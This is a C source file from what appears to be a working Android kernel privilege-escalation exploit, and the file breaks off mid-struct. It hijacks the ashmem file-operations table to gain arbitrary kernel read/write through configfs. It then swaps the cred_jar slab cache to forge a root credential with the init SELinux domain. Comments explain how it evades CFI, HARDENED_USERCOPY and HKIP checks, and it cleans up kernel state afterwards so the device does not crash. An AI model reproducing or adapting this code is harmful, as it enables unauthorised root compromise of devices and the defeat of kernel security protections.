/*
 * fops — CFI helpers + try_cfi_stage cred/fk3/rootsvc orchestration.
 * Layer: orchestration.
 * Target-agnostic logic; all device-specific offsets live in target.h.
 */
#include "common.h"
#include <poll.h>
#include <dirent.h>
#include <sys/ioctl.h>
#include <sys/un.h>
#include <grp.h>
#include <termios.h>
#include <fnmatch.h>

#include "relay.h"
#include "hvc_rw.h"
#include "selinux_spoof.h"

#define PSELECT_CFI_ROUTE_ATTEMPTS 24

/*
 * The in-process pselect route
 */

atomic_int cfi_stage_done;
atomic_int exploit_abort;
ssize_t cfi_write_ret = -1;
ssize_t cfi_read_ret = -1;
ssize_t cfi_read_slot_ret = -1;
ssize_t cfi_owner_ret = -1;
ssize_t cfi_restore_ret = -1;
/* Set when a failed CFI stage could not put ashmem_misc.fops back.  A later
 * attempt in the same boot would then open /dev/ashmem with f_op == NULL and
 * any close() of that fd dies in filp_close -> CFI failure -> blackbox reboot
 * (pstore 127s, target 0x30).  The supervisor must not retry in that state. */
int cfi_restore_failed;
uint64_t fops_before;
uint64_t fops_after;
int cfi_attempts;
int pipe_stage_attempts;
int cfi_dirty_seen;
int cfi_last_step;
int cfi_last_errno;
int kaslr_done;
uint64_t kaslr_base;
uint64_t kaslr_slide;
uint64_t slide_bootid_before;
uint64_t slide_bootid_after;
uint64_t slide_bootid_want;
ssize_t slide_bootid_restore_ret = -1;
int g_exp64_pid; /* set by api.c on child completion */

int repair_fake_fops_llseek(int fd) {
  uint64_t llseek = text_addr(NOOP_LLSEEK);
  uint64_t after = 0;
  uintptr_t slot = fake_fops + FOPS_LLSEEK_OFF;
  errno = 0;
  ssize_t wr = configfs_write_once(fd, slot, &llseek, sizeof(llseek));
  int wr_errno = errno;
  errno = 0;
  ssize_t rd = configfs_read_once(fd, slot, &after, sizeof(after));
  int rd_errno = errno;
  int ok =
      wr == (ssize_t)sizeof(llseek) && rd == (ssize_t)sizeof(after) && after == llseek;
  pr_info("cfi repair llseek ok=%d wr=%zd(%d) rd=%zd(%d) after=%016llx "
          "want=%016llx\n",
          ok, wr, wr_errno, rd, rd_errno, (unsigned long long)after,
          (unsigned long long)llseek);
  return ok;
}

int restore_slide_boot_id(int fd) {
  /* random_table[4].data == sysctl_bootid (verified in the image at
   * 0xffffffc013acb880 / 0x3e39cdc); writing the canonical value back is a
   * no-op that doubles as an "arbitrary read/write works" check. */
  /* NB: SLIDE_*_DATA / SLIDE_SYSCTL_BOOTID are P0_DATA_ALIAS forms (linear
   * map, phys-load based).  canon_addr() expects a *link-time image* address,
   * so use the *_IMAGE variants — passing the alias yields garbage like
   * 0xffffff973e14b880 and the read faults the kernel. */
  uintptr_t boot_id_data = canon_addr(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE);
  slide_bootid_want = canon_addr(SLIDE_SYSCTL_BOOTID_IMAGE);
  if (getenv("CFI_SKIP_BOOTID")) {
    pr_warning("cfi skip-bootid set\n");
    return 1;
  }
  pr_info("bootid: read %016zx\n", boot_id_data);
  ssize_t r0 = configfs_read_once(fd, boot_id_data, &slide_bootid_before,
                                  sizeof(slide_bootid_before));
  pr_info("bootid: read ret=%zd before=%016llx errno=%d\n", r0,
          (unsigned long long)slide_bootid_before, errno);
  pr_info("bootid: write %016zx <- %016llx\n", boot_id_data,
          (unsigned long long)slide_bootid_want);
  slide_bootid_restore_ret = configfs_write_once(fd, boot_id_data, &slide_bootid_want,
                                                 sizeof(slide_bootid_want));
  pr_info("bootid: write ret=%zd errno=%d\n", slide_bootid_restore_ret, errno);
  configfs_read_once(fd, boot_id_data, &slide_bootid_after, sizeof(slide_bootid_after));
  pr_info("slide restore boot_id data pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), slide_bootid_restore_ret, (unsigned long long)slide_bootid_before,
          (unsigned long long)slide_bootid_want, (unsigned long long)slide_bootid_after,
          errno);
  int boot_id_restored = slide_bootid_restore_ret == (ssize_t)sizeof(slide_bootid_want) &&
                         slide_bootid_after == slide_bootid_want;

#ifdef SLIDE_RB_PARENT_TYPE_RESTORE
  uintptr_t parent_type = canon_addr(SLIDE_LOGGERS_0_1_IMAGE) + sizeof(uint64_t);
  uint64_t type_before = 0;
  uint64_t type_after = 0;
  uint64_t type_want = SLIDE_RB_PARENT_TYPE_RESTORE;
  configfs_read_once(fd, parent_type, &type_before, sizeof(type_before));
  ssize_t type_restore_ret =
      configfs_write_once(fd, parent_type, &type_want, sizeof(type_want));
  configfs_read_once(fd, parent_type, &type_after, sizeof(type_after));
  pr_info("slide restore rb parent type pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), type_restore_ret, (unsigned long long)type_before,
          (unsigned long long)type_want, (unsigned long long)type_after, errno);
  return boot_id_restored && type_restore_ret == (ssize_t)sizeof(type_want) &&
         type_after == type_want;
#else
  return boot_id_restored;
#endif
}

static void gid0_dbg(const char *fmt, ...);

/* ---- wall-clock bounded waits ------------------------------------------- *
 * usleep() on this device sleeps much longer than requested (measured:
 * usleep(100) ~190us, usleep(5000) ~9.7ms -- timer slack), so the old
 * "for (t < 100000) usleep(100)" comment "tight poll" was really a ~19 s
 * fake-cred_jar window, during which any other CPU allocating a cred walks the
 * bogus cpu_slab.  Every handshake here is bounded by real elapsed time. */
static double now_ms(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return (double)ts.tv_sec * 1000.0 + (double)ts.tv_nsec / 1e6;
}
static int wait_u32(volatile uint32_t *f, uint32_t want, double ms) {
  double t0 = now_ms();
  while (now_ms() - t0 < ms) {
    if (*f == want)
      return 1;
    usleep(200);
  }
  return *f == want;
}

/* The fake kmem_cache's cpu_slab is per-CPU.  Hard-coding CORE=0 is wrong when
 * the shell's cpuset excludes CPU0: sched_setaffinity() then fails, the worker
 * migrates between the allowed CPUs, and the unshare allocation misses the
 * fake cache.  Pick from the mask we actually have and verify the pin. */
static int pin_cpu_checked(unsigned *cpu_out) {
  cpu_set_t cur, one, back;
  CPU_ZERO(&cur);
  if (sched_getaffinity(0, sizeof(cur), &cur) != 0)
    return -1;
  int cpu = -1;
  for (int i = 0; i < CPU_SETSIZE; i++) {
    if (CPU_ISSET(i, &cur)) {
      cpu = i;
      break;
    }
  }
  if (cpu < 0)
    return -1;
  CPU_ZERO(&one);
  CPU_SET(cpu, &one);
  if (sched_setaffinity(0, sizeof(one), &one) != 0)
    return -1;
  CPU_ZERO(&back);
  if (sched_getaffinity(0, sizeof(back), &back) != 0)
    return -1;
  if (!CPU_ISSET(cpu, &back))
    return -1;
  unsigned got = ~0u;
  syscall(SYS_getcpu, &got, NULL, NULL);
  *cpu_out = got;
  return got == (unsigned)cpu ? 0 : -1;
}

static uint32_t ld32_at(const unsigned char *p) {
  uint32_t v;
  memcpy(&v, p, 4);
  return v;
}
static uint64_t ld64_at(const unsigned char *p) {
  uint64_t v;
  memcpy(&v, p, 8);
  return v;
}

/* ---- HKIP per-pid root bits --------------------------------------------- *
 * hkip_check_uid_root()/hkip_check_gid_root() (critdata.c:77/117) pass as soon
 * as the caller's bit is set, otherwise they re-derive root from the LIVE cred
 * and force_sig(SIGKILL) on a mismatch -- that is what silently executed the
 * worker in the GIDPATCH run (stage stayed 0, /proc/<worker> gone).  The
 * bitmaps are only write-trapped (ROWM), so the physical path can read them:
 * this is the direct measurement of whether copy_process()'s gate (fork.c:2051)
 * will allow the next fork, instead of inferring it from relay_ready. */
static void hkip_bits(struct hvc_rw *h, int pid, int *uid_bit, int *gid_bit) {
  *uid_bit = -1;
  *gid_bit = -1;
  if (pid <= 0 || pid >= PID_MAX_DEFAULT_V)
    return; /* hkip_get_bit(): pos >= max => false, no byte to read */
  uintptr_t ub = canon_addr(KIMAGE_TEXT_BASE + HKIP_UID_ROOT_BITS_OFF);
  uintptr_t gb = canon_addr(KIMAGE_TEXT_BASE + HKIP_GID_ROOT_BITS_OFF);
  uintptr_t ob = (uintptr_t)(pid >> 3) & ~(uintptr_t)7;
  uint64_t wu = 0, wg = 0;
  if (hvc_read_at(h, ub + ob, &wu, 8) != 0)
    return;
  if (hvc_read_at(h, gb + ob, &wg, 8) != 0)
    return;
  unsigned sh = (unsigned)(((pid >> 3) & 7) * 8 + (pid & 7));
  *uid_bit = (int)((wu >> sh) & 1ULL);
  *gid_bit = (int)((wg >> sh) & 1ULL);
}
static void hkip_report(int fd, const char *tag, int pid) {
  struct hvc_rw h = {.fd = fd, .blk = (uintptr_t)~0ULL};
  int u = -1, g = -1;
  hkip_bits(&h, pid, &u, &g);
  pr_info("hkip: %s pid=%d uid_bit=%d gid_bit=%d\n", tag, pid, u, g);
  fsync(1);
}
/* Symbol/bit-layout sanity: init (pid 1) is root on both sides, so its bits
 * must read 1; a plain shell task must read 0/0.  If that does not hold, the
 * offsets are wrong and every hkip_report() below must be ignored. */
static void hkip_selftest(int fd) {
  struct hvc_rw h = {.fd = fd, .blk = (uintptr_t)~0ULL};
  int u1 = -1, g1 = -1, us = -1, gs = -1;
  hkip_bits(&h, 1, &u1, &g1);
  hkip_bits(&h, getpid(), &us, &gs);
  pr_info("hkip: selftest init(1)=%d/%d (want 1/1) shell(%d)=%d/%d (want 0/0)\n", u1,
          g1, getpid(), us, gs);
  fsync(1);
}

/* Kernel-space test for pointers taken from the task list.  The configfs path
 * memcpy's straight out of the kernel, so an unmapped VA is not an error we get
 * back -- it faults inside copy_to_user and the box reboots.  LIST_POISON*
 * (0xdead...) and userspace both fail this test. */
static int kv_space(uintptr_t p) { return (p >> 48) == 0xffffULL && p; }

/* task_struct of a leader, walked from init_task.tasks (offsets live-verified
 * by the [ADB_VERIFY] block and reused by hvc3_pi_cleanup). */
static uintptr_t hvc_find_task(struct hvc_rw *h, int pid) {
  uintptr_t it = canon_addr(SLIDE_INIT_TASK_IMAGE);
  uint64_t nx = 0;
  if (hvc_read_at(h, it + TS_TASKS_OFF, &nx, 8) != 0)
    return 0;
  for (int g = 0; g < 8192 && nx && nx != it + TS_TASKS_OFF; g++) {
    if (!kv_space((uintptr_t)nx))
      break;
    uintptr_t t = (uintptr_t)nx - TS_TASKS_OFF;
    uint32_t p = 0;
    if (hvc_read_at(h, t + TS_PID_OFF, &p, 4) != 0)
      break;
    if ((int)p == pid)
      return t;
    if (hvc_read_at(h, (uintptr_t)nx, &nx, 8) != 0)
      break;
  }
  return 0;
}

/* &struct_pid->numbers[init_level].nr for that task, found by value signature
 * instead of by a guessed struct-pid layout: scan every pointer in the
 * task_struct for an object holding { pid, &init_pid_ns } adjacently.  The
 * match is self-validating (the dword must equal the pid we searched for), so a
 * wrong PIDTYPE offset can never be written by mistake. */
static uintptr_t pid0_find_nr(struct hvc_rw *h, uintptr_t T, int pid) {
  uintptr_t ipns = canon_addr(KIMAGE_TEXT_BASE + INIT_PID_NS_OFF);
  for (int so = 0x400; so < 0x830; so += 8) {
    uint64_t P = 0;
    if (hvc_read_at(h, T + (unsigned)so, &P, 8) != 0)
      continue;
    if ((P >> 48) != 0xffffULL || !P)
      continue;
    for (int base = 0; base <= 0x80; base += 0x80) {
      unsigned char w[0x80];
      memset(w, 0, sizeof(w));
      if (hvc_read_at(h, (uintptr_t)P + base, w, sizeof(w)) != 0)
        break;
      if (base == 0 && ld32_at(w + 4) > 4)
        continue; /* struct pid->level must be a small ns depth */
      for (int i = 0; i + 12 <= (int)sizeof(w); i += 4) {
        if (ld32_at(w + i) != (uint32_t)pid)
          continue;
        if (ld64_at(w + i + 8) != (uint64_t)ipns)
          continue;
        return (uintptr_t)P + (unsigned)base + (unsigned)i;
      }
    }
  }
  return 0;
}

/* Two-phase cred_jar takeover, split across processes because the worker's
 * SVC_SID (init) domain is denied the ashmem ioctl the configfs primitive
 * needs:
 *   parent: gid0_arm_fake_jar()  -> cred_jar points at our fake cache
 *   worker: setresuid(0)         -> prepare_creds() hands out fobj
 *   parent: gid0_finish_fake_jar() -> fobj->security = inherited blob, restore
 *   worker: setresuid(0)         -> live cred with the inherited domain
 * With unchanged ids neither syscall needs a capability, and both commits run
 * hkip_update_xid_root() on creds whose uid/gid bits are already set. */
/* Two-phase cred_jar takeover.  NOTE: the fake cache's cpu_slab is only valid
 * on CORE, so the global cred_jar must be restored ASAP after the worker's
 * commit -- any other CPU allocating a cred inside the window walks a bogus
 * per-cpu slab (kmem_cache_alloc freelist poison).  A per-cpu-freelist hijack
 * would remove the race, but it requires READING the real cred_jar's internals
 * (cpu_slab/offset/random), which HARDENED_USERCOPY forbids via the configfs
 * read path (usercopy_abort on the 'kmem_cache' slab object, pstore 211s).
 * So we keep the fake-jar swap and keep the window as tight as possible. */
/* The arm used by r1 must hand out an object that is NOT the live cred.  If it
 * returns the object current->cred already points at, prepare_creds() sets
 * new->usage=1 and the syscall then ends in __put_cred(new) with new ==
 * current->cred -> BUG_ON at cred.c:151 (PANIC_ON_OOPS).  WLZ only escapes that
 * because its setresgid() commit replaces the page-backed cred before r1; when
 * that commit fails (HKIP/SEPc policy difference) the alias is deterministic,
 * so r1 gets its own slot.  Free range: ebitmap ends @0x2a80, strva starts
 * @0x2c00, so 0x2b00..0x2ba8 (object_size 0xa8) belongs to nobody. */
#define FAKE_FOBJ2_OFF 0x2b00
static int gid0_arm_fake_jar(int fd, uint64_t *real_jar_out, uintptr_t obj) {
  /* Must run on the same CPU the worker is pinned to (CORE): the fake cache's
   * cpu_slab is `fake_cpu_slab - __per_cpu_offset[cpu]`. */
  unsigned cpu = ~0u;
  if (pin_cpu_checked(&cpu) != 0)
    return 0;
  uint64_t poff = 0;
  configfs_read_once(fd, canon_addr(PER_CPU_OFFSET) + cpu * 8, &poff, sizeof(poff));
  uint64_t real_jar = 0;
  if (configfs_read_once(fd, canon_addr(CRED_JAR_SYM), &real_jar, sizeof(real_jar)) !=
      8) {
    return 0;
  }
  uintptr_t fcache = page_base + 0x2000;
  uintptr_t fcpu = page_base + 0x2100;
  unsigned char cb[0x100];
  memset(cb, 0, sizeof(cb));
  put64(cb, 0x00, (uint64_t)(fcpu - (uintptr_t)poff));
  put32(cb, 0x1c, 0xa8);
  for (size_t o = 0; o < sizeof(cb); o += 0x38) {
    size_t n = sizeof(cb) - o;
    if (n > 0x38) {
      n = 0x38;
    }
    configfs_write_once(fd, fcache + o, cb + o, n);
  }
  unsigned char ub[0x18];
  memset(ub, 0, sizeof(ub));
  put64(ub, 0x00, obj);
  put64(ub, 0x10, fcpu);
  configfs_write_once(fd, fcpu, ub, sizeof(ub));
  /* s->random==0 and s->offset==0, so bswap64(obj) decodes to NULL: this is the
   * single-object freelist terminator, not a self link. */
  uint64_t enc = __builtin_bswap64((uint64_t)obj);
  configfs_write_once(fd, obj, &enc, sizeof(enc));
  uint64_t fj = fcache;
  if (configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &fj, sizeof(fj)) != 8) {
    uint64_t rj = real_jar;
    configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &rj, sizeof(rj));
    return 0;
  }
  *real_jar_out = real_jar;
  return 1;
}

static void gid0_finish_fake_jar(int fd, uint64_t real_jar, uintptr_t target_sec,
                                 uintptr_t fobj) {
  if (target_sec && (target_sec >> 48) == 0xffffULL) {
    configfs_write_once(fd, fobj + CRED_SECURITY_OFF, &target_sec, sizeof(target_sec));
  }
  uint64_t rj = real_jar;
  configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &rj, sizeof(rj));
}

/* Persistent per-commit trace.  The cred hand-off ends in a kernel BUG on the
 * failure path, so the markers have to survive the reboot: /data/local/tmp is
 * real storage and O_SYNC pushes each line out before the next syscall.
 * /dev/.hagisk_dev is tmpfs (lost on panic) and only kept as the fallback sink
 * for the case where the SELinux domain of the writing process may not touch
 * shell_data_file.  The fd is opened once, before the worker fork, so a marker
 * costs one write() inside the fake-jar window. */
static int g_gid0_fd = -1;

static void gid0_dbg_fd(void) {
  if (g_gid0_fd >= 0) {
    return;
  }
  g_gid0_fd = open("/data/local/tmp/gid0.dbg",
                   O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC | O_SYNC, 0666);
  if (g_gid0_fd < 0) {
    g_gid0_fd = open("/dev/.hagisk_dev/gid0.dbg",
                     O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0666);
  }
}

static void gid0_dbg(const char *fmt, ...) {
  gid0_dbg_fd();
  if (g_gid0_fd < 0) {
    return;
  }
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  char b[320];
  int n = snprintf(b, sizeof(b), "t=%6llu p=%d ",
                   (unsigned long long)(ts.tv_sec * 1000 + ts.tv_nsec / 1000000),
                   (int)getpid());
  if (n < 0 || n >= (int)sizeof(b)) {
    return;
  }
  va_list ap;
  va_start(ap, fmt);
  int m = vsnprintf(b + n, sizeof(b) - (size_t)n, fmt, ap);
  va_end(ap);
  if (m <= 0) {
    return;
  }
  n += m;
  if (n > (int)sizeof(b)) {
    n = (int)sizeof(b);
  }
  ssize_t w = write(g_gid0_fd, b, (size_t)n);
  (void)w;
}

/* Post-exploit PI cleanup: the waiter thread's task->pi_blocked_on still
 * references the consumed fake waiter on its frozen kernel stack.  A later
 * PI chain walk that reaches it re-enters our stale tree and oopses
 * (rt_mutex_adjust_prio_chain+0x1f8 ldar [x25], x25=[pi_state+0x38]=NULL,
 * victim = exp64 thread, pstore 389s).  Null the pointer through the
 * physical (hvc) path -- task_struct via copy_*_user trips HARDENED_USERCOPY.
 * Locate: leader task by pid via init_task.tasks@0x538/pid@0x640; thread
 * circle via thread_node (offset derived by matching tgid+comm); pi_blocked_on
 * by the stamped-waiter signature waiter+0x30 == fake_task (page_base+0x2380,
 * stack.c efds+16). */
static void hvc3_pi_cleanup(int fd, uintptr_t page_base, int child) {
  if (child <= 0)
    return;
  struct hvc_rw h = {.fd = fd, .blk = (uintptr_t)~0ULL};
  uintptr_t ft = page_base + 0x2380;
  uintptr_t it = canon_addr(SLIDE_INIT_TASK_IMAGE);
  uintptr_t L = 0;
  uint64_t nx = 0;
  if (hvc_read_at(&h, it + TS_TASKS_OFF, &nx, 8) != 0)
    return;
  for (int g = 0; g < 8192 && nx && nx != it + TS_TASKS_OFF; g++) {
    uintptr_t t = (uintptr_t)nx - 0x538;
    uint32_t pid = 0;
    if (hvc_read_at(&h, t + TS_PID_OFF, &pid, 4) != 0)
      break;
    if ((int)pid == child) {
      L = t;
      break;
    }
    if (hvc_read_at(&h, (uintptr_t)nx, &nx, 8) != 0)
      break;
  }
  if (!L) {
    pr_warning("pi_clean: leader pid=%d not found\n", child);
    return;
  }
  int tn = -1;
  for (int off = 0x540; off < 0x7f0; off += 8) {
    uint64_t e = 0;
    uint32_t tgid = 0;
    char cm[16];
    if (hvc_read_at(&h, L + off, &e, 8) != 0 || !e || e == L + (uint64_t)off)
      continue;
    uintptr_t T = (uintptr_t)e - off;
    if (hvc_read_at(&h, T + TS_TGID_OFF, &tgid, 4) != 0 || (int)tgid != child)
      continue;
    memset(cm, 0, sizeof(cm));
    if (hvc_read_at(&h, T + TS_COMM_OFF, cm, 15) != 0)
      continue;
    if (strncmp(cm, "cve-exp64", 9) == 0) {
      tn = off;
      break;
    }
  }
  if (tn < 0) {
    pr_warning("pi_clean: thread_node offset not found\n");
    return;
  }
  int nulled = 0;
  uint64_t e = 0;
  if (hvc_read_at(&h, L + tn, &e, 8) != 0)
    return;
  for (int g = 0; g < 64 && e && (uintptr_t)(e - tn) != L; g++) {
    uintptr_t T = (uintptr_t)e - tn;
    /* Fast path: task_struct->pi_blocked_on is known to sit at +0x900 on
     * this build.  Only fall back to the blind window when that slot does
     * not hold our stamped waiter (saves ~120 hvc reads per task). */
    uint64_t P = 0, tk = 0;
    if (hvc_read_at(&h, T + TS_PI_BLOCKED_ON_OFF, &P, 8) == 0 &&
        P >= 0xffffff8000000000ULL && P < 0xffffffc000000000ULL &&
        hvc_read_at(&h, (uintptr_t)P + FAKE_WAITER_TASK_OFF, &tk, 8) == 0 && tk == ft) {
      uint64_t zero = 0;
      if (hvc_write_at(&h, T + TS_PI_BLOCKED_ON_OFF, &zero, 8) == 0) {
        uint64_t chk = 1;
        hvc_read_at(&h, T + TS_PI_BLOCKED_ON_OFF, &chk, 8);
        if (!chk) {
          pr_success("pi_clean: task %016llx pi_blocked_on@+0x%x nulled\n",
                     (unsigned long long)T, 0x900);
          nulled++;
        }
      }
      if (hvc_read_at(&h, (uintptr_t)e, &e, 8) != 0)
        break;
      continue;
    }
    for (int po = 0x818; po < 0xD00; po += 8) {
      uint64_t P = 0, tk = 0;
      if (po == 0x900) /* already probed above */
        continue;
      if (hvc_read_at(&h, T + po, &P, 8) != 0)
        break;
      if (P < 0xffffff8000000000ULL || P >= 0xffffffc000000000ULL)
        continue;
      if (hvc_read_at(&h, (uintptr_t)P + FAKE_WAITER_TASK_OFF, &tk, 8) != 0)
        continue;
      if (tk == ft) {
        uint64_t zero = 0;
        if (hvc_write_at(&h, T + po, &zero, 8) == 0) {
          uint64_t chk = 1;
          hvc_read_at(&h, T + po, &chk, 8);
          if (!chk) {
            pr_success("pi_clean: task %016llx pi_blocked_on@+0x%x nulled\n",
                       (unsigned long long)T, po);
            nulled++;
          }
        }
        break;
      }
    }
    if (hvc_read_at(&h, (uintptr_t)e, &e, 8) != 0)
      break;
  }
  pr_info("pi_clean: done nulled=%d\n", nulled);
}

int try_cfi_stage(void) {
  cfi_attempts++;
  if (!kaslr_done) {
    /* Without the runtime image base every write target is a guess; a wrong
     * 8-byte write into .data can wedge the device. */
    cfi_last_step = 12;
    cfi_last_errno = 0;
    return 0;
  }
  int fd = open_ashmem_device();
  int dirty = 0;
  int can_read_back = 0;
  /* pread==0 is real-ashmem read_iter EOF: misc.fops was NEVER hijacked, so
   * there is nothing to restore and the boot is safe to retry.  Only a
   * hijacked-but-wrong table (ret>0 mismatch / ret<0) needs restore+poison. */
  int not_hijacked = 0;

  if (fd < 0) {
    cfi_last_step = 11;
    cfi_last_errno = errno;
    return 0;
  }

  uintptr_t misc_fops = canon_addr(ASHMEM_MISC_FOPS);
  uint64_t pre_fops = 0;
  ssize_t pre_rb = configfs_read_once(fd, misc_fops, &pre_fops, sizeof(pre_fops));
  if (pre_rb != (ssize_t)sizeof(pre_fops) || pre_fops != fake_fops) {
    pr_warning("cfi misc_fops mismatch ret=%zd target=%016zx "
               "read=%016llx want=%016zx errno=%d\n",
               pre_rb, misc_fops, (unsigned long long)pre_fops, fake_fops, errno);
    fops_before = pre_fops;
    not_hijacked = (pre_rb == 0);
    cfi_last_step = 4;
    cfi_last_errno = errno;
    goto fail;
  }

  char payload[] = "CFI_FRIENDLY_CONFIGFS_BIN_WRITE_OK";
  ssize_t n = configfs_write_once(fd, binwrite_target, payload, sizeof(payload));
  cfi_write_ret = n;
  pr_info("cfi write ret=%zd errno=%d\n", n, errno);
  if (n != (ssize_t)sizeof(payload)) {
    cfi_last_step = 1;
    cfi_last_errno = errno;
    goto fail;
  }
  dirty = 1;
  cfi_dirty_seen = 1;

  /* exp64 rb-write collateral: fake_fops.llseek (+0x08, the "parent" rb
   * node's rb_right during the one-child erase) now holds the write target
   * address, so a lseek() on an ashmem fd would branch into .data.  Repair it
   * through the intact .write slot.  Best-effort only: the read-back can fail
   * on kernels where the forged configfs_buffer layout differs, and the real
   * verification of both primitives is the CFI read below. */
  if (!repair_fake_fops_llseek(fd)) {
    pr_warning("cfi llseek repair incomplete (continuing)\n");
    cfi_last_step = 2;
    cfi_last_errno = errno;
  }

  can_read_back = 1;

  char readback[sizeof(payload)];
  memset(readback, 0, sizeof(readback));
  ssize_t r = configfs_read_once(fd, binwrite_target, readback, sizeof(readback));
  cfi_read_ret = r;
  pr_info("cfi read ret=%zd errno=%d\n", r, errno);
  if (r != (ssize_t)sizeof(readback) || memcmp(readback, payload, sizeof(payload)) != 0) {
    cfi_last_step = 3;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t original_fops = canon_addr(ASHMEM_FOPS);
  pr_info("cfi step: restore misc_fops=%016zx <- %016llx\n", misc_fops,
          (unsigned long long)original_fops);
  ssize_t restore =
      configfs_write_once(fd, misc_fops, &original_fops, sizeof(original_fops));
  pr_info("cfi step: restore done ret=%zd errno=%d\n", restore, errno);
  cfi_restore_ret = restore;
  if (restore != (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 5;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t before = 0;
  ssize_t rb = configfs_read_once(fd, misc_fops, &before, sizeof(before));
  fops_before = before;
  if (rb != (ssize_t)sizeof(before) || before != original_fops) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }

  pr_info("cfi step: slide boot_id restore\n");
  if (!restore_slide_boot_id(fd)) {
    cfi_last_step = 10;
    cfi_last_errno = errno;
    goto fail;
  }

  if (!kaslr_done) {
    cfi_last_step = 9;
    cfi_last_errno = errno;
    goto fail;
  }

  /* Live verification of init_task and task_struct offsets from bootunpack */
  {
    uintptr_t it = canon_addr(INIT_TASK);
    char comm[16];
    memset(comm, 0, sizeof(comm));
    configfs_read_once(fd, it + TS_COMM_OFF, comm, sizeof(comm) - 1);

    uint32_t pid_tgid[2] = {0xdead, 0xdead};
    configfs_read_once(fd, it + TS_PID_OFF, pid_tgid, sizeof(pid_tgid));

    uint64_t creds[2] = {0, 0};
    configfs_read_once(fd, it + TS_REAL_CRED_OFF, creds, sizeof(creds));

    uint64_t tasks_ptrs[2] = {0, 0};
    configfs_read_once(fd, it + TS_TASKS_OFF, tasks_ptrs, sizeof(tasks_ptrs));

    pr_success("[ADB_VERIFY] init_task @ %016zx: comm=\"%s\" pid=%u tgid=%u\n", it, comm,
               pid_tgid[0], pid_tgid[1]);
    pr_success(
        "[ADB_VERIFY] real_cred=%016llx cred=%016llx (expected init_cred=%016zx)\n",
        (unsigned long long)creds[0], (unsigned long long)creds[1],
        canon_addr(INIT_CRED));
    pr_success("[ADB_VERIFY] tasks.next=%016llx tasks.prev=%016llx "
               "(self_init_task+0x538=%016zx)\n",
               (unsigned long long)tasks_ptrs[0], (unsigned long long)tasks_ptrs[1],
               it + TS_TASKS_OFF);
  }

  /* DIAG_READ: live-verify the usercopy switches and cred_jar geometry using
   * the still-hijacked ashmem fd (misc_fops already restored, so exiting here
   * leaves no dangling fops).  Stops before any cred takeover / hvc / pipe. */
  if (getenv("DIAG_READ")) {
    uintptr_t fb = canon_addr(KIMAGE_TEXT_BASE + 0x26204ccULL);
    uintptr_t pw = canon_addr(KIMAGE_TEXT_BASE + 0x3482de4ULL);
    /* NB: bypass_usercopy_checks (+0x126206b8) is __ro_after_init/PRMEM and
     * NOT readable via configfs (translation fault); do not touch it here. */
    uintptr_t ms = canon_addr(KIMAGE_TEXT_BASE + 0x2620378ULL);
    uintptr_t vb = canon_addr(KIMAGE_TEXT_BASE + 0x3c7e810ULL);
    uintptr_t cj = canon_addr(KIMAGE_TEXT_BASE + 0x3c846d0ULL);
    uintptr_t pc = canon_addr(KIMAGE_TEXT_BASE + 0x34835f0ULL);
    uint32_t fb_v = 0, pw_v = 0;
    uint64_t ms_v = 0, vb_v = 0, jar = 0;
    configfs_read_once(fd, fb, &fb_v, 4);
    configfs_read_once(fd, pw, &pw_v, 4);
    configfs_read_once(fd, ms, &ms_v, 8);
    configfs_read_once(fd, vb, &vb_v, 8);
    configfs_read_once(fd, cj, &jar, 8);
    pr_success("[DIAG] usercopy_fallback=%u panic_on_warn=%u "
               "memstart=%016llx vabits=%llu cred_jar=%016llx\n",
               fb_v, pw_v, (unsigned long long)ms_v, (unsigned long long)vb_v,
               (unsigned long long)jar);
    uint64_t poff[8] = {0};
    configfs_read_once(fd, pc, poff, sizeof(poff));
    for (int i = 0; i < 8; i++)
      pr_success("[DIAG] per_cpu_offset[%d]=%016llx\n", i, (unsigned long long)poff[i]);
    /* DIAG_PIPE (pipe-write whitelist / per-CPU freelist) was tried and
     * REMOVED: establishing pipe phys-r/w requires reading struct page /
     * vmemmap through configfs, which faults on WLZ.  Not viable here. */
    pr_success("[DIAG] done; exiting before cred takeover\n");
    fflush(stdout);
    _exit(0);
  }

  /* FAKEFORK3: enroll the worker's own HKIP bit through the legitimate
   * unshare(CLONE_NEWUSER) commit path, while hijacking cred_jar so that
   * commit installs a cred at our known VA (fobj).  The parent then patches
   * fobj back to init_user_ns + uid 0, and the worker forks the executor.
   *
   * Why: hkip_set_bit() BUGs when the EL2 HVC refuses; the HVC for a *child*
   * pid during fork appears to be refused while the caller's own bit is still
   * false.  unshare's commit_creds() sets cap_permitted=CAP_FULL_SET and
   * calls hkip_update_xid_root() on the CURRENT pid, which is the same
   * operation that `toybox unshare -U` performs successfully on this device.
   */
  const char *env_fk3 = getenv("FAKEFORK3");
  int run_fk3 = (!env_fk3 || strcmp(env_fk3, "0") != 0);
  if (run_fk3) {
    setvbuf(stdout, NULL, _IONBF, 0);
    pr_info("rootsvc: stage enter\n");
    const char *env_svc = getenv("ROOTSVC");
    int svc_mode = (!env_svc || strcmp(env_svc, "0") != 0);
    struct sid_probe_shm {
      volatile uint32_t go;
      volatile uint32_t svc_go;
      volatile uint32_t relay_ready;
      /* Set by the parent once policydb->permissive_map carries the init
       * domain's bit: from then on the init-domain relay may read the
       * shell_data_file su.cmd channel and execve /system/bin/sh for real. */
      volatile uint32_t perm_ok;
      /* Parent stashes the inherited security blob here
       * (user memory, so it never depends on the kernel-page primitive), the
       * worker reports its setresgid/recommit outcome back for the log. */
      volatile uint64_t gid0_orig_sec;
      volatile uint32_t gid0_stage;
      volatile int32_t gid0_sg;
      volatile int32_t gid0_gr;
      volatile int32_t gid0_rs;
      volatile uint32_t gid0_uid;
      volatile uint32_t gid0_gid;
      /* The worker's own errno values.  They cannot travel through stdout or
